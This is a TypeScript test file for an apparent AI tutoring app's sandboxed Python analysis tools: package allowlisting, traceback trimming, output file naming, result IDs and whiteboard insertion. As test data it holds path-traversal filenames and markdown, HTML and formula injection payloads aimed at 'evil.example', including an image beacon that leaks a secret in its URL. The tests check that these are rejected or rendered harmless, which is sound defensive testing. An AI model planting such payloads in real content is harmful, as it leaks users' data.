/**
 * Python 資料分析（SPEC §12.9）：套件解析、錯誤訊息、給 AI 的介面（檔案、產生的檔案、結果編號）、run_python 與 insert_result 工具。
 * Pyodide 本身在瀏覽器裡實測（下載、沙盒、套件）；這裡用假的 PythonEngine。
 */
import { describe, expect, it, vi } from "vitest";
import { MemoryStore } from "../storage/memory";
import { Vfs, type MountLoader } from "../agent/vfs";
import { executeTool, toolsForMode, type TurnState, type WhiteboardHost } from "../agent/tools";
import { readFigureMeta } from "../figure/svgFile";
import { PackageIndex, type LockFile } from "./packages";
import { cleanTraceback } from "./traceback";
import { clipOutput, createPythonAccess, outputsMount, safeOutputPath, uniqueId } from "./access";
import { PythonTimeoutError, type PythonEngine, type PythonRunReport } from "./runtime";
import { PYODIDE_BASE, PYPI_PACKAGES } from "./manifest";
import { interruptedMessage, outputsField } from "../session/stopped";
import { renderMarkdown } from "../lib/markdown";

const pkg = (name: string, depends: string[] = [], imports = [name]) => ({ name, version: "1", file_name: `${name}-1.whl`, sha256: `sha-${name}`, depends, imports });
/** 縮小版的 pyodide-lock.json */
const LOCK: LockFile = {
  info: { python: "3.14.2" },
  packages: {
    numpy: pkg("numpy"),
    "python-dateutil": pkg("python-dateutil", ["six"], ["dateutil"]),
    six: pkg("six"),
    pytz: pkg("pytz"),
    pandas: pkg("pandas", ["numpy", "python-dateutil", "pytz"]),
    matplotlib: pkg("matplotlib", ["numpy", "pillow"]),
    pillow: pkg("pillow", [], ["PIL"]),
    scipy: pkg("scipy", ["numpy"]),
    "scikit-learn": pkg("scikit-learn", ["scipy", "joblib"], ["sklearn"]),
    joblib: pkg("joblib"),
    lxml: pkg("lxml"),
    "typing-extensions": pkg("typing-extensions", [], ["typing_extensions"]),
    xlrd: pkg("xlrd"),
    requests: pkg("requests", ["urllib3"]),
    urllib3: pkg("urllib3"),
  },
};

describe("套件解析（只允許清單內的）", () => {
  const index = new PackageIndex(LOCK);

  it("import 的名稱對到套件：子模組看最上層（scipy.stats → scipy）、sklearn → scikit-learn；標準函式庫略過", () => {
    expect(index.packagesForImports(["scipy.stats", "sklearn.linear_model", "os", "json", "pandas"])).toEqual(["scipy", "scikit-learn", "pandas"]);
  });

  it("相依套件一起載入，相依的在前", () => {
    const r = index.resolve(["pandas"]);
    expect(r.pyodide.map((p) => p.name)).toEqual(["numpy", "six", "python-dateutil", "pytz", "pandas"]);
    expect(r.rejected).toEqual([]);
  });

  it("Pyodide 有、但不在 App 允許清單的套件（requests）列為不允許，不下載", () => {
    const names = index.packagesForImports(["requests"]);
    expect(names).toEqual(["requests"]);
    const r = index.resolve(names);
    expect(r.rejected).toEqual(["requests"]);
    expect(r.pyodide).toEqual([]);
  });

  it("PyPI 的套件照相依順序（openpyxl 之前先 et-xmlfile），python-docx 的 lxml 從 Pyodide 來", () => {
    const r = index.resolve(index.packagesForImports(["openpyxl", "docx"]));
    expect(r.pypi.map((p) => p.name)).toEqual(["et-xmlfile", "openpyxl", "python-docx"]);
    expect(r.pyodide.map((p) => p.name)).toEqual(["lxml", "typing-extensions"]);
  });

  it("程式沒有 import 但套件內部會用到的：to_excel → openpyxl，.xls → xlrd，df.plot → matplotlib", () => {
    expect(index.implicitPackages("df.to_excel('a.xlsx')")).toEqual(["openpyxl"]);
    expect(index.implicitPackages("pd.read_excel('/data/a.xls')")).toEqual(["openpyxl", "xlrd"]);
    expect(index.implicitPackages("df.plot(kind='bar')")).toEqual(["matplotlib"]);
    expect(index.implicitPackages("print(1)")).toEqual([]);
  });

  it("wb.table 內部用 pandas、wb.figure 用 matplotlib：程式沒有 import 也一起載入（別名、from import 也認得）", () => {
    expect(index.implicitPackages("wb.table({'n': [2, 4]})")).toEqual(["pandas"]);
    expect(index.implicitPackages("wb . table([[1, 2]], '表')")).toEqual(["pandas"]);
    expect(index.implicitPackages("import wb as w\nw.table({'n': [1]})")).toEqual(["pandas"]);
    expect(index.implicitPackages("from wb import table, figure\ntable({'n': [1]})")).toEqual(["pandas", "matplotlib"]);
    expect(index.implicitPackages("from wb import *")).toEqual(["pandas", "matplotlib", "pillow"]);
    // wb.image 內部用 Pillow
    expect(index.implicitPackages("wb.image(arr, '裁好的圖')")).toEqual(["pillow"]);
    expect(index.implicitPackages("wb.figure(title='圖')")).toEqual(["matplotlib"]);
    expect(index.implicitPackages("mywb.table(x)\nwb.tables = 1")).toEqual([]);
    expect(index.implicitPackages("table = 1\nfigure = 2")).toEqual([]);
  });

  it("下載的檔案：Pyodide 的從官方 CDN（SHA-256 照 lock），PyPI 的照 manifest", () => {
    const files = index.files(index.resolve(["xlrd", "openpyxl"]));
    expect(files).toContainEqual(expect.objectContaining({ url: `${PYODIDE_BASE}xlrd-1.whl`, sha256: "sha-xlrd" }));
    const openpyxl = PYPI_PACKAGES.find((p) => p.name === "openpyxl")!;
    expect(files).toContainEqual(expect.objectContaining({ url: openpyxl.url, sha256: openpyxl.sha256 }));
  });

  it("jieba 只有原始碼包：記下要解開的資料夾", () => {
    const jieba = index.resolve(["jieba"]).pypi[0];
    expect(jieba.name).toBe("jieba");
    expect(jieba.sdist).toBe("jieba-0.42.1/jieba/");
  });
});

describe("錯誤訊息只留 AI 的程式那幾層", () => {
  it("去掉 Pyodide 內部的呼叫（含 Python 3.14 的「...<10 lines>...」）", () => {
    const raw = [
      "Traceback (most recent call last):",
      '  File "/lib/python314.zip/_pyodide/_base.py", line 597, in eval_code_async',
      "    await CodeRunner(",
      "    ...<10 lines>...",
      "    .run_async(globals, locals)",
      '  File "<exec>", line 3, in <module>',
      '  File "<exec>", line 2, in f',
      "ZeroDivisionError: division by zero",
    ].join("\n");
    expect(cleanTraceback(raw)).toBe(['Traceback (most recent call last):', '  File "<exec>", line 3, in <module>', '  File "<exec>", line 2, in f', "ZeroDivisionError: division by zero"].join("\n"));
  });

  it("太長時留開頭和最後幾行", () => {
    const raw = ["Traceback (most recent call last):", ...Array.from({ length: 60 }, (_, i) => `  File "/lib/x.py", line ${i}, in g`), "ValueError: bad"].join("\n");
    const out = cleanTraceback(raw, 20).split("\n");
    expect(out.length).toBe(20);
    expect(out[0]).toBe("Traceback (most recent call last):");
    expect(out.at(-1)).toBe("ValueError: bad");
    expect(out.some((l) => l.includes("省略"))).toBe(true);
  });
});

describe("產生的檔案的檔名", () => {
  it("不能跳出 outputs/", () => {
    expect(safeOutputPath("摘要.xlsx")).toBe("摘要.xlsx");
    expect(safeOutputPath("圖/a.png")).toBe("圖/a.png");
    expect(safeOutputPath("./a.csv")).toBe("a.csv");
    expect(safeOutputPath("../a.csv")).toBeNull();
    expect(safeOutputPath("a/../../b")).toBeNull();
    expect(safeOutputPath("C:\\x")).toBeNull();
  });

  it("印出來的內容超過上限就截斷並說明", () => {
    expect(clipOutput("abc", 10)).toBe("abc");
    expect(clipOutput("x".repeat(30), 10)).toMatch(/^x{10}\n…（後面還有 20 字沒有顯示/);
  });
});

/* ------------------------------------------------------------------------- */

const enc = new TextEncoder();
/** 回給 AI 的內容裡的結果編號（#<順序>-<隨機碼>） */
const idsIn = (content: string) => [...content.matchAll(/#(\d+-[0-9a-z]{6})/g)].map((m) => m[1]);
const DIR = "projects/p/attempts/a1";

function fakeEngine(reports: Array<Partial<PythonRunReport> | Error>) {
  const run = vi.fn(async () => {
    const r = reports.shift();
    if (r instanceof Error) throw r;
    return { stdout: "", results: [], outputs: [], seconds: 0.12, installed: [], rejected: [], freshState: false, ...r } as PythonRunReport;
  });
  return { run, dispose: vi.fn() } as unknown as PythonEngine & { run: typeof run };
}

/** 附件是原檔（bytes），講義是整理過的文字（text） */
function testVfs(store: MemoryStore): Vfs {
  const mount: MountLoader = async () => ({
    files: [
      { path: "/this/attachments/成績.xlsx", title: "成績", bytes: async () => new Uint8Array([1, 2, 3]), text: async () => "| 表格 |" },
      { path: "/course/ch1/lecture.md", title: "講義", text: async () => "# 第一講" },
      { path: "/this/attachments/影片.mp4", title: "影片", video: { kind: "file", store: "x.mp4" } },
    ],
    dirs: [],
  });
  return new Vfs([mount, outputsMount(store, DIR)], 8000);
}

function setup(reports: Array<Partial<PythonRunReport> | Error>, opts: { readLimit?: number; maxRuns?: number } = {}) {
  const store = new MemoryStore();
  const engine = fakeEngine(reports);
  const outputs: string[] = [];
  const access = createPythonAccess({
    store,
    dir: DIR,
    engine,
    vfs: () => testVfs(store),
    settings: () => ({ timeout: 60, maxRuns: opts.maxRuns ?? 8, readLimit: opts.readLimit ?? 8000 }),
    svgToPng: async () => "data:image/png;base64,PNG",
    onOutputs: (p) => outputs.push(...p),
  });
  return { store, engine, access, outputs };
}

describe("給 AI 的介面：檔案、產生的檔案、結果編號", () => {
  it("帶入的檔案：附件用原檔、講義用整理過的文字，放在 /data 的同一個路徑", async () => {
    const { engine, access } = setup([{ stdout: "ok\n" }]);
    const out = await access.run({ code: "print('ok')", files: ["/this/attachments/成績.xlsx", "course/ch1/lecture.md"] });
    expect(out.ok).toBe(true);
    const req = (engine.run.mock.calls as unknown as Array<[unknown]>)[0][0] as { files: Array<{ path: string; bytes: Uint8Array }>; timeoutSec: number };
    expect(req.files.map((f) => f.path)).toEqual(["/this/attachments/成績.xlsx", "/course/ch1/lecture.md"]);
    expect([...req.files[0].bytes]).toEqual([1, 2, 3]);
    expect(new TextDecoder().decode(req.files[1].bytes)).toBe("# 第一講");
    expect(req.timeoutSec).toBe(60);
    expect(out.content).toContain("帶入的檔案：/data/this/attachments/成績.xlsx、/data/course/ch1/lecture.md");
  });

  it("files 帶 PDF 的某一頁：App 先畫成圖片交給 Python（/data/<PDF 的路徑>-page-<n>.png）；不能畫時說明", async () => {
    const store = new MemoryStore();
    const engine = fakeEngine([{ stdout: "ok" }, {}]);
    const pdfMount: MountLoader = async () => ({ files: [{ path: "/this/documents/講義.pdf", title: "講義", bytes: async () => enc.encode("%PDF-") }], dirs: [] });
    const render = vi.fn(async () => ({ dataUrl: "data:image/png;base64,UE5H" }));
    const make = (renderPdfPage?: typeof render) =>
      createPythonAccess({ store, dir: DIR, engine, vfs: () => new Vfs([pdfMount], 8000), settings: () => ({ timeout: 60, maxRuns: 8, readLimit: 8000 }), renderPdfPage });
    const out = await make(render).run({ code: "from PIL import Image", files: ["/this/documents/講義.pdf#page=3"] });
    expect(render).toHaveBeenCalledWith(expect.any(Uint8Array), 3);
    const req = (engine.run.mock.calls as unknown as Array<[{ files: Array<{ path: string; bytes: Uint8Array }> }]>)[0][0];
    expect(req.files.map((f) => f.path)).toEqual(["/this/documents/講義.pdf-page-3.png"]);
    expect(new TextDecoder().decode(req.files[0].bytes)).toBe("PNG");
    expect(out.content).toContain("/data/this/documents/講義.pdf-page-3.png");
    expect((await make().run({ code: "1", files: ["/this/documents/講義.pdf#page=1"] })).content).toMatch(/不能把 PDF 的頁畫成圖片/);
    expect((await make(render).run({ code: "1", files: ["/this/沒有.pdf#page=1"] })).content).toMatch(/找不到 \/this\/沒有\.pdf/);
  });

  it("找不到的檔案、影片：不執行，說明原因", async () => {
    const { engine, access } = setup([]);
    expect((await access.run({ code: "1", files: ["/this/attachments/沒有.csv"] })).content).toMatch(/找不到 \/this\/attachments\/沒有\.csv/);
    expect((await access.run({ code: "1", files: ["/this/attachments/影片.mp4"] })).content).toMatch(/沒有內容可以給 Python/);
    expect((await access.run({ code: "  " })).content).toMatch(/code 不可為空/);
    expect(engine.run).not.toHaveBeenCalled();
  });

  it("產生的檔案存進對話的 outputs/：不合法的檔名不存；下一次可以用 /this/outputs/ 帶入（這一輪剛產生的也可以）", async () => {
    const { store, engine, access, outputs } = setup([
      { outputs: [{ path: "摘要.xlsx", bytes: enc.encode("XLSX") }, { path: "../偷跑.txt", bytes: enc.encode("x") }] },
      { stdout: "" },
    ]);
    const out = await access.run({ code: "df.to_excel('摘要.xlsx')" });
    expect(outputs).toEqual([expect.stringMatching(/^run-1-[0-9a-z]{6}\/摘要\.xlsx$/)]);
    const rel = outputs[0];
    expect(new TextDecoder().decode(await store.readBytes(`${DIR}/outputs/${rel}`))).toBe("XLSX");
    expect(await store.exists(`${DIR}/偷跑.txt`)).toBe(false);
    expect(await store.exists(`${DIR}/outputs/偷跑.txt`)).toBe(false);
    expect(out.content).toContain(`/this/outputs/${rel}（4 B）`);
    expect(out.content).toContain("沒有存下的檔案：../偷跑.txt（檔名不合法）");
    await access.run({ code: "pd.read_excel(...)", files: [`/this/outputs/${rel}`] });
    const req = (engine.run.mock.calls as unknown as Array<[unknown]>)[1][0] as { files: Array<{ path: string; bytes: Uint8Array }> };
    expect(new TextDecoder().decode(req.files[0].bytes)).toBe("XLSX");
  });

  it("每次執行的檔案放在自己的 run-<順序>-<隨機碼>/：同名的檔案不蓋掉之前的（舊回覆下載到的是當次的檔案）", async () => {
    const { store, access, outputs } = setup([{ outputs: [{ path: "摘要.xlsx", bytes: enc.encode("第一次") }] }, {}, { outputs: [{ path: "摘要.xlsx", bytes: enc.encode("第二次") }, { path: "圖/a.png", bytes: enc.encode("PNG") }] }]);
    await access.run({ code: "1" });
    await access.run({ code: "沒有檔案" });
    const out = await access.run({ code: "2" });
    const read = async (rel: string) => new TextDecoder().decode(await store.readBytes(`${DIR}/outputs/${rel}`));
    expect(outputs).toEqual([expect.stringMatching(/^run-1-\w{6}\/摘要\.xlsx$/), expect.stringMatching(/^run-2-\w{6}\/摘要\.xlsx$/), expect.stringMatching(/^run-2-\w{6}\/圖\/a\.png$/)]);
    expect(await read(outputs[0])).toBe("第一次");
    expect(await read(outputs[1])).toBe("第二次");
    expect(await read(outputs[2])).toBe("PNG");
    expect(outputs[1].split("/")[0]).toBe(outputs[2].split("/")[0]);
    expect(out.content).toContain(`/this/outputs/${outputs[1]}`);
  });

  it("最新的執行資料夾不見了：新的資料夾名稱不會和它一樣（舊回覆的下載找不到，不會拿到新的檔案）", async () => {
    const { store, access, outputs } = setup([{ outputs: [{ path: "report.txt", bytes: enc.encode("舊") }] }, { outputs: [{ path: "report.txt", bytes: enc.encode("第二次") }] }, { outputs: [{ path: "report.txt", bytes: enc.encode("新") }] }]);
    await access.run({ code: "1" });
    await access.run({ code: "2" });
    const lost = outputs[1];
    await store.remove(`${DIR}/outputs/${lost.split("/")[0]}`);
    await access.run({ code: "3" });
    // 順序可以再用一次（2），但整個名稱不同
    expect(outputs[2]).toMatch(/^run-2-\w{6}\/report\.txt$/);
    expect(outputs[2]).not.toBe(lost);
    expect(await store.exists(`${DIR}/outputs/${lost}`)).toBe(false);
    expect(new TextDecoder().decode(await store.readBytes(`${DIR}/outputs/${outputs[0]}`))).toBe("舊");
  });

  it("存檔失敗：這個檔案列在沒有存下的檔案，其他照常", async () => {
    const { store, access, outputs } = setup([{ outputs: [{ path: "壞.csv", bytes: enc.encode("x") }, { path: "好.csv", bytes: enc.encode("y") }] }]);
    const write = store.writeBytes.bind(store);
    vi.spyOn(store, "writeBytes").mockImplementation(async (p, d) => {
      if (p.endsWith("壞.csv")) throw new Error("磁碟已滿");
      return write(p, d);
    });
    const out = await access.run({ code: "1" });
    expect(out.content).toContain("沒有存下的檔案：壞.csv（存檔失敗：磁碟已滿）");
    expect(outputs).toEqual([expect.stringMatching(/^run-1-\w{6}\/好\.csv$/)]);
    expect(await store.exists(`${DIR}/outputs/${outputs[0]}`)).toBe(true);
  });

  it("結果編號（<順序>-<隨機碼>）在這個對話裡一直往上加；圖附給模型看；依編號拿得回表格與圖", async () => {
    const { store, access } = setup([
      { results: [{ kind: "table", title: "各班平均", header: ["班", "平均"], cells: [["甲", "80"]] }] },
      { results: [{ kind: "figure", title: "分數分布", svg: "<svg xmlns='http://www.w3.org/2000/svg'/>" }] },
    ]);
    const first = await access.run({ code: "wb.table(df)" });
    const [t] = idsIn(first.content);
    expect(t).toMatch(/^1-[0-9a-z]{6}$/);
    expect(first.content).toContain(`#${t} 表格「各班平均」1 列 × 2 欄`);
    const second = await access.run({ code: "wb.figure()" });
    const [f] = idsIn(second.content);
    expect(f).toMatch(/^2-[0-9a-z]{6}$/);
    expect(second.content).toContain(`#${f} 圖「分數分布」`);
    expect(second.images).toEqual([{ label: `Python 結果 #${f}：分數分布`, dataUrl: "data:image/png;base64,PNG" }]);
    expect((await access.result(t))?.cells).toEqual([["甲", "80"]]);
    expect((await access.result(f))?.svg).toContain("<svg");
    expect((await access.result(f))?.code).toBe("wb.figure()");
    expect(await access.result("3-abcdef")).toBeUndefined();
    // 編號會放進檔名：樣子不對的一律找不到
    expect(await access.result("../x")).toBeUndefined();
    expect(await access.result("x/../../secret")).toBeUndefined();
    // 一份結果一個檔案，沒有共用的索引
    expect((await store.list(`${DIR}/python`)).map((e) => e.name).sort()).toEqual([`result-${t}.json`, `result-${f}.json`, `result-${f}.svg`].sort());
  });

  it("結果資料夾暫時讀不到：不存新結果、不動之前的，告訴 AI 之前的結果都還在", async () => {
    const table = { kind: "table" as const, title: "表", header: ["a"], cells: [["1"]] };
    const { store, access } = setup([{ results: [table] }, { results: [{ ...table, title: "新表" }] }]);
    const [t] = idsIn((await access.run({ code: "wb.table(df)" })).content);
    const list = store.list.bind(store);
    const spy = vi.spyOn(store, "list").mockImplementation(async (d) => {
      if (d.endsWith("/python")) throw new Error("資料夾被占用");
      return list(d);
    });
    const out = await access.run({ code: "wb.table(df2)" });
    expect(out.ok).toBe(false);
    expect(out.content).toContain("結果（1 個）沒有存下：資料夾被占用。之前的結果都還在");
    spy.mockRestore();
    expect((await store.list(`${DIR}/python`)).map((e) => e.name)).toEqual([`result-${t}.json`]);
    expect((await access.result(t))?.title).toBe("表");
  });

  it("最新的結果不見了：新結果的編號和它不同，舊的引用照樣找不到（不會拿到新的表格）", async () => {
    const table = (title: string) => ({ kind: "table" as const, title, header: ["a"], cells: [[title]] });
    const { store, access } = setup([{ results: [table("表1")] }, { results: [table("表2")] }, { results: [table("新表")] }]);
    await access.run({ code: "1" });
    const [lost] = idsIn((await access.run({ code: "2" })).content);
    await store.remove(`${DIR}/python/result-${lost}.json`);
    expect(await access.result(lost)).toBeUndefined();
    const [fresh] = idsIn((await access.run({ code: "3" })).content);
    expect(fresh).toMatch(/^2-/);
    expect(fresh).not.toBe(lost);
    expect(await access.result(lost)).toBeUndefined();
    expect((await access.result(fresh))?.cells).toEqual([["新表"]]);
  });

  it("一份結果壞掉、不見：不影響別的；壞掉的說壞掉（不會拿到別的結果）", async () => {
    const table = (title: string) => ({ kind: "table" as const, title, header: ["a"], cells: [[title]] });
    const { store, access } = setup([{ results: [table("舊表")] }, { results: [{ kind: "figure", title: "舊圖", svg: "<svg id='a'/>" }] }, { results: [table("新表")] }]);
    const [t] = idsIn((await access.run({ code: "wb.table(df)" })).content);
    const [f] = idsIn((await access.run({ code: "wb.figure()" })).content);
    // 表格的資料壞掉；圖的資料不見（圖檔還在：順序 2 占著）
    await store.writeBytes(`${DIR}/python/result-${t}.json`, enc.encode("{壞掉"));
    await store.remove(`${DIR}/python/result-${f}.json`);
    const [n] = idsIn((await access.run({ code: "wb.table(df3)" })).content);
    expect(n).toMatch(/^3-/);
    await expect(access.result(t)).rejects.toThrow(`結果 #${t} 的資料壞掉了`);
    expect(await access.result(f)).toBeUndefined();
    expect((await access.result(n))?.cells).toEqual([["新表"]]);
    // 格式不對（不是這個編號的、少了欄位）也算壞掉
    await store.writeBytes(`${DIR}/python/result-${t}.json`, enc.encode(JSON.stringify({ id: n, kind: "table", title: "x", header: [], cells: [] })));
    await expect(access.result(t)).rejects.toThrow(`結果 #${t} 的資料壞掉了`);
  });

  it("隨機碼避開現有的編號；同一個順序發很多次也不重複", () => {
    const taken = new Set<string>();
    for (let i = 0; i < 2000; i++) {
      const id = uniqueId(7, taken);
      expect(id).toMatch(/^7-[0-9a-z]{6}$/);
      expect(taken.has(id)).toBe(false);
      taken.add(id);
    }
  });

  it("錯誤、不允許的套件、全新的環境都告訴 AI；出錯時 ok 是 false", async () => {
    const { access } = setup([{ error: "ModuleNotFoundError: No module named 'requests'", rejected: ["requests"], freshState: true, stdout: "前面印的\n" }]);
    const out = await access.run({ code: "import requests" });
    expect(out.ok).toBe(false);
    expect(out.content).toContain("執行時發生錯誤");
    expect(out.content).toContain("不允許的套件（不在 App 允許的清單，沒有下載）：requests");
    expect(out.content).toContain("這次是全新的 Python 環境");
    expect(out.content).toContain("【印出來的內容】\n前面印的");
    expect(out.summary).toMatch(/執行 Python 出錯/);
  });

  it("印出來的內容照讀取上限截斷", async () => {
    const { access } = setup([{ stdout: "y".repeat(5000) }], { readLimit: 2000 });
    const out = await access.run({ code: "print('y'*5000)" });
    expect(out.content).toContain("後面還有 3000 字沒有顯示");
  });

  it("逾時：說明已停止、變數清空，建議拆小或調高上限", async () => {
    const { access } = setup([new PythonTimeoutError(60)]);
    const out = await access.run({ code: "while True: pass" });
    expect(out.ok).toBe(false);
    expect(out.content).toMatch(/超過時間上限（60 秒）.*拆小/s);
    expect(out.summary).toBe("Python 逾時（60 秒）");
  });

  it("按了停止：說明使用者停止了（不是 Python 壞了）", async () => {
    const { access } = setup([new DOMException("已停止", "AbortError")]);
    const out = await access.run({ code: "1" });
    expect(out.ok).toBe(false);
    expect(out.content).toContain("使用者按了停止");
    expect(out.summary).toBe("Python 已停止");
  });
});

describe("這一輪沒有正常結束：Python 已經存好的檔案照樣有下載按鈕", () => {
  const trace = [{ kind: "observation" as const, title: "🐍 執行 Python（0.5 秒，1 個檔案）", detail: "" }];

  it("按了停止：停止的訊息附上這一輪的檔案（去掉重複）", () => {
    const m = interruptedMessage(new DOMException("已停止", "AbortError"), trace, outputsField(["run-1/摘要.xlsx", "run-1/摘要.xlsx", "run-2/圖.png"]));
    expect(m.stopped).toBe(true);
    expect(m.outputs).toEqual(["run-1/摘要.xlsx", "run-2/圖.png"]);
    expect(m.actions).toEqual(["🐍 執行 Python（0.5 秒，1 個檔案）"]);
  });

  it("出錯：錯誤訊息也附上檔案與其他已經發生的（學習者畫像）", () => {
    const m = interruptedMessage(new Error("連線中斷"), trace, { profile: [{ field: "x", text: "y" }] as never, ...outputsField(["run-1/a.csv"]) });
    expect(m.error).toBe(true);
    expect(m.text).toContain("連線中斷");
    expect(m.outputs).toEqual(["run-1/a.csv"]);
    expect(m.profile).toBeTruthy();
  });

  it("沒有產生檔案：不加 outputs", () => {
    expect(outputsField([])).toEqual({});
    expect("outputs" in interruptedMessage(new Error("x"), [], outputsField([]))).toBe(false);
  });
});

/* ------------------------------------------------------------------------- */

function memoryHost(initial = ""): WhiteboardHost & { board: string; figures: Map<string, string> } {
  const h = {
    board: initial,
    figures: new Map<string, string>(),
    getMarkdown: () => h.board,
    applyAgentEdit(md: string) {
      h.board = md;
    },
    saveFigure(path: string, svg: string) {
      h.figures.set(path, svg);
    },
    getFigure: (path: string) => h.figures.get(path),
    svgToPng: async () => null,
    generateImage: async () => ({ dataUrl: "", width: 1, height: 1 }),
  };
  return h;
}

const turn = (mode: TurnState["mode"] = "chat"): TurnState => ({ mode, boardEdits: 0, python: true });

describe("run_python、insert_result 工具", () => {
  it("每個模式都能分析；只能讀的模式（提示、費曼）不能把結果放上白板；總導師兩個都有", () => {
    const names = (mode: TurnState["mode"], extra = false) => toolsForMode(mode, { python: true, ...(extra ? { extra: [] } : {}) }).map((t) => t.function.name);
    expect(names("chat")).toEqual(expect.arrayContaining(["run_python", "insert_result"]));
    expect(names("hint")).toContain("run_python");
    expect(names("hint")).not.toContain("insert_result");
    expect(names("feynman")).not.toContain("insert_result");
    expect(names("chat", true)).toEqual(expect.arrayContaining(["run_python", "insert_result"]));
    expect(toolsForMode("chat", {}).map((t) => t.function.name)).not.toContain("run_python");
  });

  it("每輪最多執行次數照設定：超過就拒絕並說明", async () => {
    const { access } = setup([{}, {}], { maxRuns: 2 });
    const host = Object.assign(memoryHost(), { python: access });
    const t = turn();
    expect((await executeTool("run_python", { code: "1" }, host, t)).ok).toBe(true);
    expect((await executeTool("run_python", { code: "2" }, host, t)).ok).toBe(true);
    const third = await executeTool("run_python", { code: "3" }, host, t);
    expect(third.ok).toBe(false);
    expect(third.content).toContain("這一輪已經執行了 2 次 Python");
  });

  it("insert_result 放表格：前後留空行，加上粗體標題；數字照結果寫入", async () => {
    const { access } = setup([{ results: [{ kind: "table", title: "各班平均", header: ["班", "平均"], cells: [["甲", "80.25"]] }] }]);
    const host = Object.assign(memoryHost("# 分析\n說明"), { python: access });
    const [id] = idsIn((await executeTool("run_python", { code: "wb.table(df)" }, host, turn())).content);
    // AI 寫成 #編號 也可以
    const out = await executeTool("insert_result", { id: `#${id}`, insert_before_line: 3, caption: "表 1 各班平均" }, host, turn());
    expect(out.ok).toBe(true);
    expect(host.board).toBe("# 分析\n說明\n\n**表 1 各班平均**\n\n| 班 | 平均 |\n| --- | --- |\n| 甲 | 80.25 |");
  });

  it("insert_result 放圖：存成白板圖檔（記下產生它的程式與檔案）、插入圖的那一行", async () => {
    const { access } = setup([{ results: [{ kind: "figure", title: "分數分布", svg: '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"/>' }] }]);
    const host = Object.assign(memoryHost("說明"), { python: access });
    const [id] = idsIn((await executeTool("run_python", { code: "plt.hist(x)", files: ["/this/attachments/成績.xlsx"] }, host, turn())).content);
    const out = await executeTool("insert_result", { id, insert_before_line: 2 }, host, turn());
    expect(out.ok).toBe(true);
    const [path, svg] = [...host.figures.entries()][0];
    expect(host.board).toBe(`說明\n\n![分數分布](${path})`);
    const meta = readFigureMeta(svg)!;
    expect(meta.origin).toBe("python");
    expect(meta.python).toEqual({ code: "plt.hist(x)", files: ["/this/attachments/成績.xlsx"], result: id, title: "分數分布" });
    expect(meta.createdBy).toBe("agent");
  });

  it("insert_result：找不到編號、少了位置都說明", async () => {
    const { access } = setup([{ results: [{ kind: "table", title: "t", header: ["a"], cells: [["1"]] }] }]);
    const host = Object.assign(memoryHost("x"), { python: access });
    const [id] = idsIn((await executeTool("run_python", { code: "wb.table(df)" }, host, turn())).content);
    expect((await executeTool("insert_result", { id: "9-abcdef", insert_before_line: 1 }, host, turn())).content).toMatch(/找不到結果 #9-abcdef/);
    // 只給順序（舊的寫法）、樣子不對：說明編號的樣子
    expect((await executeTool("insert_result", { id: 1, insert_before_line: 1 }, host, turn())).content).toMatch(/id 要是結果編號.*3-k7q2m9/);
    expect((await executeTool("insert_result", { id: "../x", insert_before_line: 1 }, host, turn())).content).toMatch(/id 要是結果編號/);
    expect((await executeTool("insert_result", { id }, host, turn())).content).toMatch(/要給 insert_before_line/);
    expect(host.board).toBe("x");
  });

  it("insert_result 放表格：儲存格是純文字，Python 給的圖片、HTML、公式語法不會在白板上生效（不會自動載入外部網址）", async () => {
    const evil = ["![追蹤](https://evil.example/t.png?d=秘密)", "<img src=https://evil.example/x.png>", "$\\href{https://evil.example}{x}$", "a|b", "`code`", "[連結](https://evil.example)"];
    const { access } = setup([{ results: [{ kind: "table", title: "t", header: ["欄!"], cells: evil.map((v) => [v]) }] }]);
    const host = Object.assign(memoryHost("x"), { python: access });
    const [id] = idsIn((await executeTool("run_python", { code: "wb.table(df)" }, host, turn())).content);
    expect((await executeTool("insert_result", { id, insert_before_line: 2 }, host, turn())).ok).toBe(true);
    const html = renderMarkdown(host.board);
    // 網址看起來像網域的部分可以變成連結（不會自動連線）；圖片、HTML、公式、程式碼都不行
    expect(html).not.toMatch(/<img|katex|<code|wb-video/);
    const cells = [...html.matchAll(/<t[dh](?:\s[^>]*)?>([\s\S]*?)<\/t[dh]>/g)].map((m) => m[1].replace(/<a href="[^"<>]*">|<\/a>/g, ""));
    expect(cells.every((c) => !c.includes("<"))).toBe(true);
    expect(cells.map((c) => c.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&amp;/g, "&"))).toEqual(["欄!", ...evil]);
  });

  it("insert_result：結果讀不到時說讀不到（不說成找不到）", async () => {
    const { store, access } = setup([{ results: [{ kind: "table", title: "t", header: ["a"], cells: [["1"]] }] }]);
    const host = Object.assign(memoryHost("x"), { python: access });
    const [id] = idsIn((await executeTool("run_python", { code: "wb.table(df)" }, host, turn())).content);
    vi.spyOn(store, "readBytes").mockRejectedValue(new Error("檔案被占用"));
    const out = await executeTool("insert_result", { id, insert_before_line: 1 }, host, turn());
    expect(out.ok).toBe(false);
    expect(out.content).toContain("讀不到 Python 的結果（檔案被占用）");
    expect(host.board).toBe("x");
  });

  it("只能讀的模式不能放上白板", async () => {
    const { access } = setup([]);
    const host = Object.assign(memoryHost("x"), { python: access });
    const out = await executeTool("insert_result", { id: "1-abcdef", insert_before_line: 1 }, host, turn("hint"));
    expect(out.ok).toBe(false);
    expect(out.content).toContain("不能修改白板");
  });
});
